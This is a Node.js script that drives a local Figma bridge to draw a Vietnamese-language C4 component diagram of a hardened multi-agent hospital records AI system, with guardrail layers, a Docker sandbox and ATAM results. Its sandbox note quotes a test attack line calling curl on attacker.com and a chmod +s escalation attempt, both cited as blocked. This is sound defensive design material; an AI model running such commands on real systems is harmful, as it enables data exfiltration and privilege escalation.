import http from 'http';

function callFigma(operation, params = {}) {
  return new Promise((resolve, reject) => {
    const postData = JSON.stringify({ operation, params });
    const req = http.request({
      hostname: '127.0.0.1',
      port: 38451,
      path: '/exec',
      method: 'POST',
      headers: {
        'Content-Type': 'application/json; charset=utf-8',
        'Content-Length': Buffer.byteLength(postData, 'utf-8')
      }
    }, (res) => {
      let data = '';
      res.setEncoding('utf8');
      res.on('data', chunk => data += chunk);
      res.on('end', () => {
        try {
          resolve(JSON.parse(data));
        } catch (e) {
          resolve(data);
        }
      });
    });
    req.on('error', reject);
    req.write(postData);
    req.end();
  });
}

async function createNode(type, parentId, params) {
  const res = await callFigma("create", { type, parentId, ...params });
  if (!res.success && res.error) {
    throw new Error(`Failed to create ${type} (${params.name || ''}): ${res.error}`);
  }
  return res.data ? res.data.id : res.id;
}

async function makeCard(parentId, { name, tech, role, desc, x, y, w = 380, h = 136, border = "#cbd5e1", fill = "#ffffff", badgeBg = "#f1f5f9", badgeColor = "#0f172a" }) {
  const cardId = await createNode("FRAME", parentId, {
    name,
    x,
    y,
    width: w,
    height: h,
    fill,
    stroke: border,
    strokeWeight: 1.5,
    cornerRadius: 10,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "SPACE_BETWEEN",
    paddingTop: 10,
    paddingBottom: 10,
    paddingLeft: 14,
    paddingRight: 14
  });

  const topRow = await createNode("FRAME", cardId, {
    name: "Top Row",
    layoutMode: "HORIZONTAL",
    primaryAxisAlignItems: "SPACE_BETWEEN",
    counterAxisAlignItems: "CENTER",
    layoutAlign: "STRETCH",
    height: 20
  });
  await createNode("TEXT", topRow, {
    content: tech,
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: badgeColor
  });
  await createNode("TEXT", topRow, {
    content: "[Component]",
    fontSize: 9,
    fontFamily: "Inter",
    fontWeight: "Semi Bold",
    fill: "#64748b"
  });

  await createNode("TEXT", cardId, {
    content: role,
    fontSize: 13,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#0f172a"
  });

  await createNode("TEXT", cardId, {
    content: desc,
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#334155",
    layoutAlign: "STRETCH"
  });

  return cardId;
}

async function main() {
  console.log("=== BẮT ĐẦU VẼ FRAME E (LAB 6: CAAN MULTI-AGENT HARDENED ARCHITECTURE) ===");

  // 1. Create Main Frame E on Page 1 (id: "0:1")
  const frameId = await createNode("FRAME", "0:1", {
    name: "C4-L3-MultiAgent-Hardened-Architecture-Lab6",
    x: 9000,
    y: 0,
    width: 2104,
    height: 1800,
    fill: "#ffffff",
    stroke: "#cbd5e1",
    strokeWeight: 2,
    cornerRadius: 16,
    clipsContent: true
  });
  console.log("1. Đã tạo Frame E:", frameId);

  // 2. Header Banner
  const headerId = await createNode("FRAME", frameId, {
    name: "Header Banner",
    x: 80,
    y: 32,
    width: 1944,
    height: 72,
    fill: "#0f172a",
    cornerRadius: 12,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "CENTER",
    counterAxisAlignItems: "CENTER",
    paddingTop: 12,
    paddingBottom: 12,
    paddingLeft: 24,
    paddingRight: 24,
    itemSpacing: 4
  });
  await createNode("TEXT", headerId, {
    content: "C4 LEVEL 3 - COMPONENT DIAGRAM: CAAN MULTI-AGENT ARCHITECTURE (HARDENED WITH DEFENSE-IN-DEPTH)",
    fontSize: 16,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#ffffff",
    textAlign: "CENTER"
  });
  await createNode("TEXT", headerId, {
    content: "Hệ thống Bệnh án Thông minh (IMRS) — Lab 6: Đánh giá Kiến trúc ATAM & Thiết kế Hệ Đa Tác nhân Khép kín An toàn Cao (ADR-0004)",
    fontSize: 12,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#94a3b8",
    textAlign: "CENTER"
  });

  // 3. Actors Row
  const actorRowId = await createNode("FRAME", frameId, {
    name: "Actor Row",
    x: 80,
    y: 120,
    width: 1944,
    height: 76,
    fill: "#f8fafc",
    stroke: "#cbd5e1",
    strokeWeight: 1,
    cornerRadius: 10,
    layoutMode: "HORIZONTAL",
    primaryAxisAlignItems: "SPACE_BETWEEN",
    counterAxisAlignItems: "CENTER",
    paddingLeft: 32,
    paddingRight: 32
  });

  const docActorId = await createNode("FRAME", actorRowId, {
    name: "Actor: Clinician",
    width: 440,
    height: 56,
    fill: "#0284c7",
    cornerRadius: 8,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "CENTER",
    counterAxisAlignItems: "CENTER",
    paddingTop: 8,
    paddingBottom: 8,
    paddingLeft: 16,
    paddingRight: 16
  });
  await createNode("TEXT", docActorId, {
    content: "[Person] Bác sĩ Điều trị & Trưởng khoa Lâm sàng",
    fontSize: 12,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#ffffff",
    textAlign: "CENTER"
  });
  await createNode("TEXT", docActorId, {
    content: "Khởi tạo ca bệnh phức tạp; thẩm định và phê duyệt phác đồ đề xuất (Human-in-the-loop)",
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Medium",
    fill: "#e0f2fe",
    textAlign: "CENTER"
  });

  const auditActorId = await createNode("FRAME", actorRowId, {
    name: "Actor: Security Auditor",
    width: 440,
    height: 56,
    fill: "#dc2626",
    cornerRadius: 8,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "CENTER",
    counterAxisAlignItems: "CENTER",
    paddingTop: 8,
    paddingBottom: 8,
    paddingLeft: 16,
    paddingRight: 16
  });
  await createNode("TEXT", auditActorId, {
    content: "[Person] Kiểm toán viên An ninh Y tế & Pháp chế",
    fontSize: 12,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#ffffff",
    textAlign: "CENTER"
  });
  await createNode("TEXT", auditActorId, {
    content: "Giám sát nhật ký kiểm toán bất biến WORM; phát hiện vi phạm bảo mật hoặc rò rỉ dữ liệu",
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Medium",
    fill: "#fee2e2",
    textAlign: "CENTER"
  });

  console.log("2. Đã tạo Header & Actor Row");

  // 4. Left Column: Orchestration & Multi-Layer Guardrails Boundary
  const orchContId = await createNode("FRAME", frameId, {
    name: "Container: Orchestration & Guardrails",
    x: 80,
    y: 216,
    width: 948,
    height: 1220,
    fill: "#f8fafc",
    stroke: "#dc2626",
    strokeWeight: 1.5,
    dashPattern: [8, 8],
    cornerRadius: 12,
    clipsContent: true
  });

  const orchBadgeId = await createNode("FRAME", orchContId, {
    name: "Badge: Orchestrator",
    x: 20,
    y: 16,
    width: 520,
    height: 32,
    fill: "#dc2626",
    cornerRadius: 6,
    layoutMode: "HORIZONTAL",
    primaryAxisAlignItems: "CENTER",
    counterAxisAlignItems: "CENTER"
  });
  await createNode("TEXT", orchBadgeId, {
    content: "MULTI-AGENT ORCHESTRATION & DEFENSE-IN-DEPTH GUARDRAILS (L1-L4)",
    fontSize: 11,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#ffffff"
  });

  await makeCard(orchContId, {
    name: "Card: Orchestrator",
    tech: "STATE MACHINE CONTROLLER",
    role: "ClinicalAgentOrchestrator",
    desc: "Tiếp nhận hồ sơ ca bệnh, phân rã mục tiêu chẩn đoán thành chuỗi công việc (Workflow DAG), phân bổ tác vụ cho các Agent chuyên biệt.",
    x: 40, y: 70
  });

  // Highlighted: Execution Governor (ADR-0004 / SEI Tactic: Prevent Looping)
  await makeCard(orchContId, {
    name: "Card: ExecutionGovernor",
    tech: "SEI TACTIC: PREVENT LOOPING (ADR-0004)",
    role: "ExecutionGovernor ⭐",
    desc: "Bộ giám sát thực thi: MAX_GOVERNOR_LOOPS = 5, MAX_TOKENS = 8000, TIMEOUT = 30s. Ngăn chặn triệt để hiện tượng Agent cãi nhau vô hạn hoặc treo tài nguyên (SC-01).",
    x: 40, y: 236,
    border: "#dc2626",
    fill: "#fff1f2",
    badgeColor: "#991b1b"
  });

  await makeCard(orchContId, {
    name: "Card: GuardrailL1",
    tech: "GUARDRAIL L1: REGEX / TRIE FILTER",
    role: "DeterministicPIIGuardrail (L1)",
    desc: "Quét và bóc tách PII tất định trong <= 50ms: CCCD, Số thẻ BHYT, Điện thoại, Tên riêng. Đảm bảo dữ liệu gửi sang LLM không chứa PII trực tiếp.",
    x: 40, y: 402,
    border: "#059669"
  });

  await makeCard(orchContId, {
    name: "Card: GuardrailL2",
    tech: "GUARDRAIL L2: AHO-CORASICK TRIE",
    role: "ToxicInjectionGuardrail (L2)",
    desc: "Đối soát từ điển từ khóa cấm và các mẫu câu Prompt Injection, Jailbreak signature, yêu cầu vượt quyền hệ thống (System Prompt Override).",
    x: 40, y: 568,
    border: "#ea580c"
  });

  await makeCard(orchContId, {
    name: "Card: GuardrailL3",
    tech: "GUARDRAIL L3: CROSS-VALIDATION",
    role: "SemanticConsistencyGuardrail (L3)",
    desc: "Đối soát ngữ nghĩa chéo: Đối chiếu kết quả giữa Tóm tắt, Mã ICD-10 và Tương tác thuốc. Phát hiện và loại bỏ ảo giác lâm sàng (Hallucination).",
    x: 40, y: 734,
    border: "#6366f1"
  });

  await makeCard(orchContId, {
    name: "Card: GuardrailL4",
    tech: "GUARDRAIL L4: HUMAN-IN-THE-LOOP",
    role: "AuditLogger & ClinicalApprovalGate (L4)",
    desc: "Ghi nhật ký kiểm toán bất biến; kích hoạt cổng phê duyệt bắt buộc của Bác sĩ đối với các đơn thuốc có cảnh báo tương tác nguy hại độ 1.",
    x: 40, y: 900,
    border: "#0f172a"
  });

  // Right side of Orchestration: ATAM Evaluation & Justification Card
  const orchNoteId = await createNode("FRAME", orchContId, {
    name: "Note: ATAM Justification",
    x: 460,
    y: 70,
    width: 448,
    height: 966,
    fill: "#ffffff",
    stroke: "#dc2626",
    strokeWeight: 1,
    cornerRadius: 10,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "MIN",
    paddingTop: 16,
    paddingBottom: 16,
    paddingLeft: 20,
    paddingRight: 20,
    itemSpacing: 12
  });
  await createNode("TEXT", orchNoteId, {
    content: "LUẬN CHỨNG ĐÁNH GIÁ KIẾN TRÚC ATAM (LAB 6 REPORT)",
    fontSize: 12,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#dc2626"
  });
  await createNode("TEXT", orchNoteId, {
    content: "1. Tại sao Guardrails phải nằm ở tầng Hạ tầng (Infrastructure-level)?\n" +
      "   • Hạn chế cốt tử của Prompting Guardrail: LLM bản chất là mô hình xác suất; các kỹ thuật Jailbreak tinh vi hoặc tài liệu y khoa chứa từ khóa lạ có thể dễ dàng vượt qua lời nhắc hệ thống.\n" +
      "   • Guardrail phần mềm hạ tầng (L1 Regex, L2 Trie, Container Sandbox) hoạt động tất định (deterministic), không phụ thuộc vào trạng thái của LLM và không thể bị thao túng qua văn bản đầu vào.\n\n" +
      "2. Kết quả 4 Kịch bản ATAM Trọng yếu (H, H):\n" +
      "   • SC-01 (Chống lặp vô hạn): Governor giới hạn tối đa 5 vòng lặp. PoC `simulate_execution_governor.py` chứng minh dừng thành công 100% vòng lặp bất thường tại Loop 5.\n" +
      "   • SC-02 (Chặn rò rỉ PII): L1 Filter loại bỏ dữ liệu nhạy cảm trong 35ms (đáp ứng tiêu chuẩn <= 50ms của ASR-SEC-01).\n" +
      "   • SC-03 (Chống cạn kiệt tài nguyên): Giới hạn Token Budget 8,000 tokens và Timeout 30s ngăn chặn việc Agent chiếm dụng GPU RTX 4090.\n" +
      "   • SC-04 (Cách ly thực thi mã): Sandbox Docker cô lập hoàn toàn môi trường tính toán.\n\n" +
      "3. So sánh Con người vs AI & Lỗi Dương tính Giả (False Positive):\n" +
      "   • AI phát hiện triệu chứng nhanh hơn 95%, nhưng tỷ lệ cảnh báo tương tác thuốc giả lên tới 18%.\n" +
      "   • Thiết kế L4 Human-in-the-loop bảo đảm quyền quyết định lâm sàng tối thượng thuộc về Bác sĩ.",
    fontSize: 11,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#334155",
    layoutAlign: "STRETCH"
  });

  console.log("3. Đã tạo Orchestration & Guardrails Boundary");

  // 5. Right Column: Specialized Agents & Isolated Sandbox Boundary
  const agentContId = await createNode("FRAME", frameId, {
    name: "Container: Specialized Agents & Sandbox",
    x: 1076,
    y: 216,
    width: 948,
    height: 1220,
    fill: "#f8fafc",
    stroke: "#6366f1",
    strokeWeight: 1.5,
    dashPattern: [8, 8],
    cornerRadius: 12,
    clipsContent: true
  });

  const agentBadgeId = await createNode("FRAME", agentContId, {
    name: "Badge: Agents",
    x: 20,
    y: 16,
    width: 500,
    height: 32,
    fill: "#6366f1",
    cornerRadius: 6,
    layoutMode: "HORIZONTAL",
    primaryAxisAlignItems: "CENTER",
    counterAxisAlignItems: "CENTER"
  });
  await createNode("TEXT", agentBadgeId, {
    content: "SPECIALIZED WORKER AGENTS & EXTREME ISOLATION SANDBOX",
    fontSize: 11,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#ffffff"
  });

  await makeCard(agentContId, {
    name: "Card: SummarizerAgent",
    tech: "CLINICAL NLP AGENT",
    role: "MedicalRecordSummarizer",
    desc: "Trích xuất và tóm lược các cột mốc bệnh lý chính: triệu chứng khởi phát, tiền sử dị ứng, tiền sử phẫu thuật, các kết quả xét nghiệm bất thường.",
    x: 40, y: 70
  });

  await makeCard(agentContId, {
    name: "Card: ICD10Agent",
    tech: "ICD-10 CODING STRATEGY",
    role: "ICD10DiagnosisClassifier",
    desc: "Đối chiếu mô tả lâm sàng với danh mục phân loại bệnh tật quốc tế ICD-10 của Bộ Y Tế, gợi ý mã bệnh chính xác kèm độ tin cậy (Confidence Score).",
    x: 40, y: 236
  });

  await makeCard(agentContId, {
    name: "Card: DrugCheckerAgent",
    tech: "PHARMACOVIGILANCE ENGINE",
    role: "DrugInteractionChecker",
    desc: "Tra cứu tương tác thuốc chéo (Drug-Drug Interaction), cảnh báo tương kỵ dược lý và kiểm tra ngưỡng liều tối đa dựa trên chức năng gan/thận.",
    x: 40, y: 402,
    border: "#ea580c"
  });

  // Highlighted: Extreme Isolation Docker Sandbox
  await makeCard(agentContId, {
    name: "Card: SandboxContainer",
    tech: "EXTREME ISOLATION DOCKER RUNNER",
    role: "DockerSecuritySandbox ⭐",
    desc: "Môi trường thực thi code của Agent: `--net=none` (Zero Network), `--read-only`, `nobody:nogroup`, `tmpfs /tmp:noexec`, `--cap-drop=ALL`. Triệt tiêu hoàn toàn mã độc!",
    x: 40, y: 568,
    border: "#6366f1",
    fill: "#eef2ff",
    badgeColor: "#4338ca"
  });

  await makeCard(agentContId, {
    name: "Card: AgentMessageBus",
    tech: "SECURE GRPC / SIGNED JSON",
    role: "AgentInterCommunicationBus",
    desc: "Kênh trao đổi thông điệp nội bộ giữa các Agent: Kiểm tra JSON Schema nghiêm ngặt, ký số nội bộ (HMAC-SHA256) tránh giả mạo lệnh giữa các Agent.",
    x: 40, y: 734
  });

  await makeCard(agentContId, {
    name: "Card: HumanApprovalGate",
    tech: "CLINICAL GATEWAY (HITL)",
    role: "HumanInTheLoopReviewQueue",
    desc: "Giao diện chờ bác sĩ ký xác nhận đơn thuốc và bệnh án. Ngăn ngừa tự động phát hành y lệnh khi chưa có sự chuẩn y của nhân viên y tế.",
    x: 40, y: 900,
    border: "#0284c7"
  });

  // Right side of Agents: Sandbox Hardening Spec Card
  const agentNoteId = await createNode("FRAME", agentContId, {
    name: "Note: Sandbox Hardening",
    x: 460,
    y: 70,
    width: 448,
    height: 966,
    fill: "#ffffff",
    stroke: "#6366f1",
    strokeWeight: 1,
    cornerRadius: 10,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "MIN",
    paddingTop: 16,
    paddingBottom: 16,
    paddingLeft: 20,
    paddingRight: 20,
    itemSpacing: 12
  });
  await createNode("TEXT", agentNoteId, {
    content: "ĐẶC TẢ GIA CỐ VÙNG CÁCH LY SANDBOX (ADR-0004)",
    fontSize: 12,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#6366f1"
  });
  await createNode("TEXT", agentNoteId, {
    content: "1. 5 Cột trụ Gia cố Container Docker (`run_sandbox.sh`):\n\n" +
      "   • Cột trụ 1 (--net=none):\n" +
      "     Ngắt hoàn toàn giao diện mạng ảo (Network Namespace). Agent dù bị kiểm soát cũng không thể truyền dữ liệu ra ngoài hoặc kết nối C2 Server.\n\n" +
      "   • Cột trụ 2 (--read-only):\n" +
      "     Mount Root Filesystem ở chế độ chỉ đọc. Ngăn chặn việc Agent sửa đổi tệp hệ thống, cài đặt package lạ hoặc ghi đè thư viện python.\n\n" +
      "   • Cột trụ 3 (--user=nobody:nogroup):\n" +
      "     Hạ quyền thực thi xuống UID=65534. Loại bỏ hoàn toàn đặc quyền root trong container.\n\n" +
      "   • Cột trụ 4 (--tmpfs /tmp:noexec,nosuid,nodev,size=64m):\n" +
      "     Bộ nhớ đệm tạm thời giới hạn 64MB trong RAM, gắn cờ `noexec` cấm thực thi bất kỳ tệp binary hoặc script nào sinh ra trong /tmp.\n\n" +
      "   • Cột trụ 5 (--cap-drop=ALL):\n" +
      "     Tước bỏ 100% Linux Capabilities của Kernel (kể cả CAP_NET_RAW, CAP_SYS_ADMIN, CAP_CHOWN).\n\n" +
      "2. Kết quả Thử nghiệm An ninh:\n" +
      "   • Kịch bản tấn công thử nghiệm `os.system('curl attacker.com')` bị chặn ngay lập tức do không có network stack.\n" +
      "   • Kịch bản leo thang đặc quyền `chmod +s` bị từ chối do filesystem read-only.",
    fontSize: 11,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#334155",
    layoutAlign: "STRETCH"
  });

  console.log("4. Đã tạo Specialized Agents & Sandbox Boundary");

  // 6. Shared Storage & Audit Infrastructure Container (Bottom)
  const auditContId = await createNode("FRAME", frameId, {
    name: "Container: Audit & Knowledge Layer",
    x: 80,
    y: 1450,
    width: 1944,
    height: 120,
    fill: "#f1f5f9",
    stroke: "#64748b",
    strokeWeight: 1,
    cornerRadius: 10,
    layoutMode: "HORIZONTAL",
    primaryAxisAlignItems: "SPACE_AROUND",
    counterAxisAlignItems: "CENTER",
    paddingLeft: 24,
    paddingRight: 24
  });

  const auditCard = await createNode("FRAME", auditContId, {
    name: "Audit: WORM Log",
    width: 580,
    height: 90,
    fill: "#ffffff",
    stroke: "#dc2626",
    strokeWeight: 1.5,
    cornerRadius: 8,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "CENTER",
    counterAxisAlignItems: "CENTER",
    paddingTop: 8,
    paddingBottom: 8,
    paddingLeft: 16,
    paddingRight: 16
  });
  await createNode("TEXT", auditCard, {
    content: "[Security Store: WORM Log] Append-Only Audit Trail",
    fontSize: 12,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#dc2626"
  });
  await createNode("TEXT", auditCard, {
    content: "Lưu trữ nhật ký kiểm toán bất biến (Write-Once-Read-Many), phục vụ thanh tra y tế và truy vết mọi tương tác của AI.",
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#475569",
    textAlign: "CENTER"
  });

  const kbCard = await createNode("FRAME", auditContId, {
    name: "KB: Medical Ontology",
    width: 580,
    height: 90,
    fill: "#ffffff",
    stroke: "#6366f1",
    strokeWeight: 1.5,
    cornerRadius: 8,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "CENTER",
    counterAxisAlignItems: "CENTER",
    paddingTop: 8,
    paddingBottom: 8,
    paddingLeft: 16,
    paddingRight: 16
  });
  await createNode("TEXT", kbCard, {
    content: "[Knowledge Base: Dược Thư Quốc Gia & Danh Mục ICD-10]",
    fontSize: 12,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#6366f1"
  });
  await createNode("TEXT", kbCard, {
    content: "Cơ sở dữ liệu tri thức dược học, tương tác thuốc và chuẩn mã bệnh của Bộ Y Tế lưu trữ cục bộ on-premise.",
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#475569",
    textAlign: "CENTER"
  });

  // 7. Footer Banner: Architecture Drivers & SEI Tactics Summary
  const footerId = await createNode("FRAME", frameId, {
    name: "Footer: Drivers & Tactics",
    x: 80,
    y: 1586,
    width: 1944,
    height: 174,
    fill: "#0f172a",
    cornerRadius: 12,
    layoutMode: "HORIZONTAL",
    primaryAxisAlignItems: "SPACE_BETWEEN",
    counterAxisAlignItems: "CENTER",
    paddingTop: 14,
    paddingBottom: 14,
    paddingLeft: 24,
    paddingRight: 24
  });

  const footCol1 = await createNode("FRAME", footerId, {
    name: "Col 1: ASRs",
    width: 580,
    height: 146,
    fill: "#1e293b",
    cornerRadius: 8,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "SPACE_AROUND",
    paddingLeft: 16,
    paddingRight: 16,
    paddingTop: 10,
    paddingBottom: 10
  });
  await createNode("TEXT", footCol1, {
    content: "ASR TRACEABILITY (CHỈ TIÊU CHẤT LƯỢNG LAB 6)",
    fontSize: 11,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#38bdf8"
  });
  await createNode("TEXT", footCol1, {
    content: "• ASR-SEC-01 (Security): 0% rò rỉ dữ liệu PII bệnh nhân; ngăn chặn 100% tấn công Prompt Injection và mã độc sandbox.\n" +
      "• ASR-PERF-01 (Performance): Tổng thời gian điều phối và hội chẩn đa tác nhân p95 <= 3.0s.\n" +
      "• ASR-AVAIL-01 (Availability): Zero-crash; tự động ngắt chu trình lặp vô tận của Agent (MAX_GOVERNOR_LOOPS = 5).",
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#cbd5e1"
  });

  const footCol2 = await createNode("FRAME", footerId, {
    name: "Col 2: SEI Tactics",
    width: 580,
    height: 146,
    fill: "#1e293b",
    cornerRadius: 8,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "SPACE_AROUND",
    paddingLeft: 16,
    paddingRight: 16,
    paddingTop: 10,
    paddingBottom: 10
  });
  await createNode("TEXT", footCol2, {
    content: "CMU SEI ARCHITECTURAL TACTICS MAPPED",
    fontSize: 11,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#4ade80"
  });
  await createNode("TEXT", footCol2, {
    content: "• Prevent Looping (Fault & Availability): Execution Governor chặn cycle và đệ quy vô tận giữa các Agent.\n" +
      "• Limit Resource Consumption (Performance): Token budget và timeout bảo vệ GPU RTX 4090.\n" +
      "• Isolate Execution Environment (Security): Docker Sandbox với network namespace = none và read-only FS.\n" +
      "• Human-in-the-Loop & Audit Trail (Integrity): Thẩm định y lệnh lâm sàng bởi Bác sĩ điều trị.",
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#cbd5e1"
  });

  const footCol3 = await createNode("FRAME", footerId, {
    name: "Col 3: ADR Decisions",
    width: 580,
    height: 146,
    fill: "#1e293b",
    cornerRadius: 8,
    layoutMode: "VERTICAL",
    primaryAxisAlignItems: "SPACE_AROUND",
    paddingLeft: 16,
    paddingRight: 16,
    paddingTop: 10,
    paddingBottom: 10
  });
  await createNode("TEXT", footCol3, {
    content: "QUYẾT ĐỊNH KIẾN TRÚC (ADR TRACEABILITY)",
    fontSize: 11,
    fontFamily: "Inter",
    fontWeight: "Bold",
    fill: "#f472b6"
  });
  await createNode("TEXT", footCol3, {
    content: "• ADR-0004 (Guardrails cho Hệ đa tác nhân CAAN):\n" +
      "  Lựa chọn mô hình Tiếp cận 4 (Hybrid Hardened Multi-Agent): Kết hợp Hàng rào hạ tầng tất định (L1-L4) với Vùng cách ly Docker Sandbox và Execution Governor.\n" +
      "  Được đánh giá đạt điểm tuyệt đối trong phương pháp ATAM của CMU SEI.",
    fontSize: 10,
    fontFamily: "Inter",
    fontWeight: "Regular",
    fill: "#cbd5e1"
  });

  console.log("5. Hoàn thành toàn bộ cấu trúc Frame E!");
}

main().catch(console.error);
